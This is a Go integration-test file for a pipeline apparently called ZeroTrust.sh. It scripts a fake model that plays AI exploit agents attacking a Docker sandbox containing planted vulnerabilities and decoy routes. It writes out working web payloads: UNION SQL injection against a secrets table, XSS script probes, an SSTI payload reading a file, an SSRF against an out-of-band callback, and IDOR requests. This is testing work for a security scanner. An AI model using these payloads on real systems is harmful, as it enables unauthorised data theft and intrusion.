//go:build integration

// Package e2e drives the whole ZeroTrust.sh pipeline against a real Docker
// sandbox with a scripted model, so no network or API key is needed. The
// scripted attack team lives here; the tests that run it are in e2e_test.go.
package e2e

import (
	"net/url"
	"strings"

	"google.golang.org/adk/v2/model"

	"github.com/hoangharry-tm/ZeroTrust.sh/internal/agent"
	"github.com/hoangharry-tm/ZeroTrust.sh/internal/oracle"
)

// Tool names (the agent package keeps these unexported; the scripted model
// addresses them by their wire name, which is stable).
const (
	toolSubmitPlan    = "submit_plan"
	toolHTTPRequest   = "http_request"
	toolOOBToken      = "oob_token"
	toolSubmitFinding = "submit_finding"
)

// Finding titles the test asserts against. Each real vulnerability and each
// decoy has a distinct title so the test can match a confirmed/unconfirmed
// finding back to the route it came from.
const (
	titleSQLi         = "SQL injection on /items"
	titleSQLiDecoy    = "SQL injection on /search (decoy, parameterised)"
	titleReflectedXSS = "Reflected XSS on /reflect"
	titleStoredXSS    = "Stored XSS via /submit rendered on /inbox"
	titleXSSDecoy     = "XSS on /safe-reflect (decoy, escaped)"
	titleSSRF         = "SSRF on /fetch"
	titleSSRFDecoy    = "SSRF on /safe-fetch (decoy, allow-listed)"
	titleIDOR         = "IDOR on /api/notes/{id}"
	titleIDORDecoy    = "IDOR on /api/mynotes/{id} (decoy, owner-checked)"
	titleSSTI         = "SSTI on /render"
	titleSSTIDecoy    = "SSTI on /hello (decoy, template variable)"
)

// qesc percent-encodes a query/body value, encoding spaces as %20 (not "+") so
// there is no ambiguity in how the target decodes them.
func qesc(s string) string {
	return strings.ReplaceAll(url.QueryEscape(s), "+", "%20")
}

// Payloads. The XSS ones embed oracle.ProbeJS() verbatim so the victim-browser
// oracle confirms execution; the SQLi/SSTI ones exfiltrate a seeded canary.
var (
	// The XSS probe the browser oracle recognises, wrapped in a <script> tag.
	xssScript  = "<script>" + oracle.ProbeJS() + "</script>"
	sqliInject = "0 UNION SELECT value FROM secrets"
	sstiInject = "{{open('/tmp/zt_ssti_flag.txt').read()}}"
)

// httpCall builds an http_request/submit-style tool call for a GET.
func get(path string) map[string]any {
	return map[string]any{"method": "GET", "url": path}
}

// submitFinding builds a submit_finding call from a title, class and PoC.
func submitFinding(class, title, route string, poc map[string]any) agent.FakeCall {
	return agent.FakeCall{Name: toolSubmitFinding, Args: map[string]any{
		"class": class,
		"title": title,
		"route": route,
		"poc":   poc,
	}}
}

// newAttackTeam builds the reactive scripted model that plays the planner and
// every per-class exploit agent. Each turn is computed from the request: the
// system instruction / first user message names the class, and the tool
// results so far drive the next step (notably reading the oob_token callback
// URL back out of the conversation for the SSRF PoC).
func newAttackTeam() *agent.ScriptedModel {
	return agent.NewScriptedModel("scripted-e2e", func(req *model.LLMRequest) agent.FakeStep {
		text := agent.RequestText(req)
		switch {
		case strings.Contains(text, "You are the planner"):
			return plannerTurn(req)
		case strings.Contains(text, "for injection vulnerabilities"):
			return injectionTurn(req)
		case strings.Contains(text, "for xss vulnerabilities"):
			return xssTurn(req)
		case strings.Contains(text, "for ssrf vulnerabilities"):
			return ssrfTurn(req)
		case strings.Contains(text, "for authz vulnerabilities"):
			return authzTurn(req)
		case strings.Contains(text, "for ssti vulnerabilities"):
			return sstiTurn(req)
		default:
			return agent.FakeStep{Text: "no action", PromptTokens: 1}
		}
	})
}

func plannerTurn(req *model.LLMRequest) agent.FakeStep {
	if agent.HasToolResult(req, toolSubmitPlan) {
		return agent.FakeStep{Text: "planned", PromptTokens: 1}
	}
	items := []any{
		map[string]any{"class": "injection", "method": "GET", "path": "/items", "rationale": "id reaches a raw SQL string"},
		map[string]any{"class": "xss", "method": "GET", "path": "/reflect", "rationale": "query reflected unescaped"},
		map[string]any{"class": "ssrf", "method": "GET", "path": "/fetch", "rationale": "url fetched server-side"},
		map[string]any{"class": "authz", "method": "GET", "path": "/api/notes/{id}", "rationale": "note served without authz"},
		map[string]any{"class": "ssti", "method": "GET", "path": "/render", "rationale": "name rendered as a template"},
	}
	return agent.FakeStep{
		Calls:        []agent.FakeCall{{Name: toolSubmitPlan, Args: map[string]any{"items": items}}},
		PromptTokens: 1,
	}
}

func injectionTurn(req *model.LLMRequest) agent.FakeStep {
	vulnURL := "/items?id=" + qesc(sqliInject)
	decoyURL := "/search?id=" + qesc(sqliInject)
	switch {
	case !agent.HasToolResult(req, toolHTTPRequest):
		return agent.FakeStep{Calls: []agent.FakeCall{{Name: toolHTTPRequest, Args: get(vulnURL)}}, PromptTokens: 1}
	case !agent.HasToolResult(req, toolSubmitFinding):
		return agent.FakeStep{Calls: []agent.FakeCall{
			submitFinding("injection", titleSQLi, "GET /items", map[string]any{
				"requests": []any{get(vulnURL)},
				"expect":   []any{"secrets canary via UNION"},
				"notes":    "id concatenated into SQL; UNION exfiltrates the secrets table",
			}),
			submitFinding("injection", titleSQLiDecoy, "GET /search", map[string]any{
				"requests": []any{get(decoyURL)},
				"notes":    "same UNION against the parameterised route; should not confirm",
			}),
		}, PromptTokens: 1}
	default:
		return agent.FakeStep{Text: "done", PromptTokens: 1}
	}
}

func xssTurn(req *model.LLMRequest) agent.FakeStep {
	reflectURL := "/reflect?q=" + qesc(xssScript)
	safeReflectURL := "/safe-reflect?q=" + qesc(xssScript)
	switch {
	case !agent.HasToolResult(req, toolHTTPRequest):
		return agent.FakeStep{Calls: []agent.FakeCall{{Name: toolHTTPRequest, Args: get(reflectURL)}}, PromptTokens: 1}
	case !agent.HasToolResult(req, toolSubmitFinding):
		storeBody := "to=victim&message=" + qesc(xssScript)
		return agent.FakeStep{Calls: []agent.FakeCall{
			submitFinding("xss", titleReflectedXSS, "GET /reflect", map[string]any{
				"requests": []any{},
				"victim":   get(reflectURL),
				"notes":    "query reflected unescaped; probe runs in the victim browser",
			}),
			submitFinding("xss", titleStoredXSS, "POST /submit", map[string]any{
				"requests": []any{map[string]any{
					"method":  "POST",
					"url":     "/submit",
					"headers": map[string]any{"Content-Type": "application/x-www-form-urlencoded"},
					"body":    storeBody,
				}},
				"victim": get("/inbox"),
				"notes":  "message stored for the victim, rendered unescaped on their /inbox",
			}),
			submitFinding("xss", titleXSSDecoy, "GET /safe-reflect", map[string]any{
				"requests": []any{},
				"victim":   get(safeReflectURL),
				"notes":    "same payload against the escaping route; should not confirm",
			}),
		}, PromptTokens: 1}
	default:
		return agent.FakeStep{Text: "done", PromptTokens: 1}
	}
}

func ssrfTurn(req *model.LLMRequest) agent.FakeStep {
	switch {
	case !agent.HasToolResult(req, toolOOBToken):
		// Mint the out-of-band token first, as the task requires.
		return agent.FakeStep{Calls: []agent.FakeCall{{Name: toolOOBToken, Args: map[string]any{}}}, PromptTokens: 1}
	case !agent.HasToolResult(req, toolHTTPRequest):
		// Fire the SSRF live at the callback URL the listener returned.
		where := oobWhere(req)
		return agent.FakeStep{Calls: []agent.FakeCall{{Name: toolHTTPRequest, Args: get("/fetch?url=" + where)}}, PromptTokens: 1}
	case !agent.HasToolResult(req, toolSubmitFinding):
		where, token := oobWhere(req), oobToken(req)
		return agent.FakeStep{Calls: []agent.FakeCall{
			submitFinding("ssrf", titleSSRF, "GET /fetch", map[string]any{
				"requests": []any{get("/fetch?url=" + where)},
				"expect":   []any{token},
				"notes":    "server fetches the attacker URL; callback hits the out-of-band sink",
			}),
			submitFinding("ssrf", titleSSRFDecoy, "GET /safe-fetch", map[string]any{
				"requests": []any{get("/safe-fetch?url=" + where)},
				"expect":   []any{token},
				"notes":    "same callback URL against the allow-listed route; should not confirm",
			}),
		}, PromptTokens: 1}
	default:
		return agent.FakeStep{Text: "done", PromptTokens: 1}
	}
}

func authzTurn(req *model.LLMRequest) agent.FakeStep {
	switch {
	case !agent.HasToolResult(req, toolHTTPRequest):
		return agent.FakeStep{Calls: []agent.FakeCall{{Name: toolHTTPRequest, Args: get("/api/notes/1")}}, PromptTokens: 1}
	case !agent.HasToolResult(req, toolSubmitFinding):
		return agent.FakeStep{Calls: []agent.FakeCall{
			submitFinding("authz", titleIDOR, "GET /api/notes/{id}", map[string]any{
				"requests": []any{get("/api/notes/1")},
				"expect":   []any{"admin note canary"},
				"notes":    "anonymous caller reads the admin's private note",
			}),
			submitFinding("authz", titleIDORDecoy, "GET /api/mynotes/{id}", map[string]any{
				"requests": []any{get("/api/mynotes/1")},
				"notes":    "same id against the owner-checked route; should not confirm",
			}),
		}, PromptTokens: 1}
	default:
		return agent.FakeStep{Text: "done", PromptTokens: 1}
	}
}

func sstiTurn(req *model.LLMRequest) agent.FakeStep {
	vulnURL := "/render?name=" + qesc(sstiInject)
	decoyURL := "/hello?name=" + qesc(sstiInject)
	switch {
	case !agent.HasToolResult(req, toolHTTPRequest):
		return agent.FakeStep{Calls: []agent.FakeCall{{Name: toolHTTPRequest, Args: get(vulnURL)}}, PromptTokens: 1}
	case !agent.HasToolResult(req, toolSubmitFinding):
		return agent.FakeStep{Calls: []agent.FakeCall{
			submitFinding("ssti", titleSSTI, "GET /render", map[string]any{
				"requests": []any{get(vulnURL)},
				"expect":   []any{"ssti flag file canary"},
				"notes":    "name concatenated into the template; {{open()}} reads the flag file",
			}),
			submitFinding("ssti", titleSSTIDecoy, "GET /hello", map[string]any{
				"requests": []any{get(decoyURL)},
				"notes":    "same payload against the template-variable route; should not confirm",
			}),
		}, PromptTokens: 1}
	default:
		return agent.FakeStep{Text: "done", PromptTokens: 1}
	}
}

// oobWhere / oobToken read the callback URL and token the oob_token tool
// returned earlier in this agent's conversation.
func oobWhere(req *model.LLMRequest) string {
	if res, ok := agent.ToolResult(req, toolOOBToken); ok {
		if w, ok := res["where"].(string); ok {
			return w
		}
	}
	return ""
}

func oobToken(req *model.LLMRequest) string {
	if res, ok := agent.ToolResult(req, toolOOBToken); ok {
		if tk, ok := res["token"].(string); ok {
			return tk
		}
	}
	return ""
}
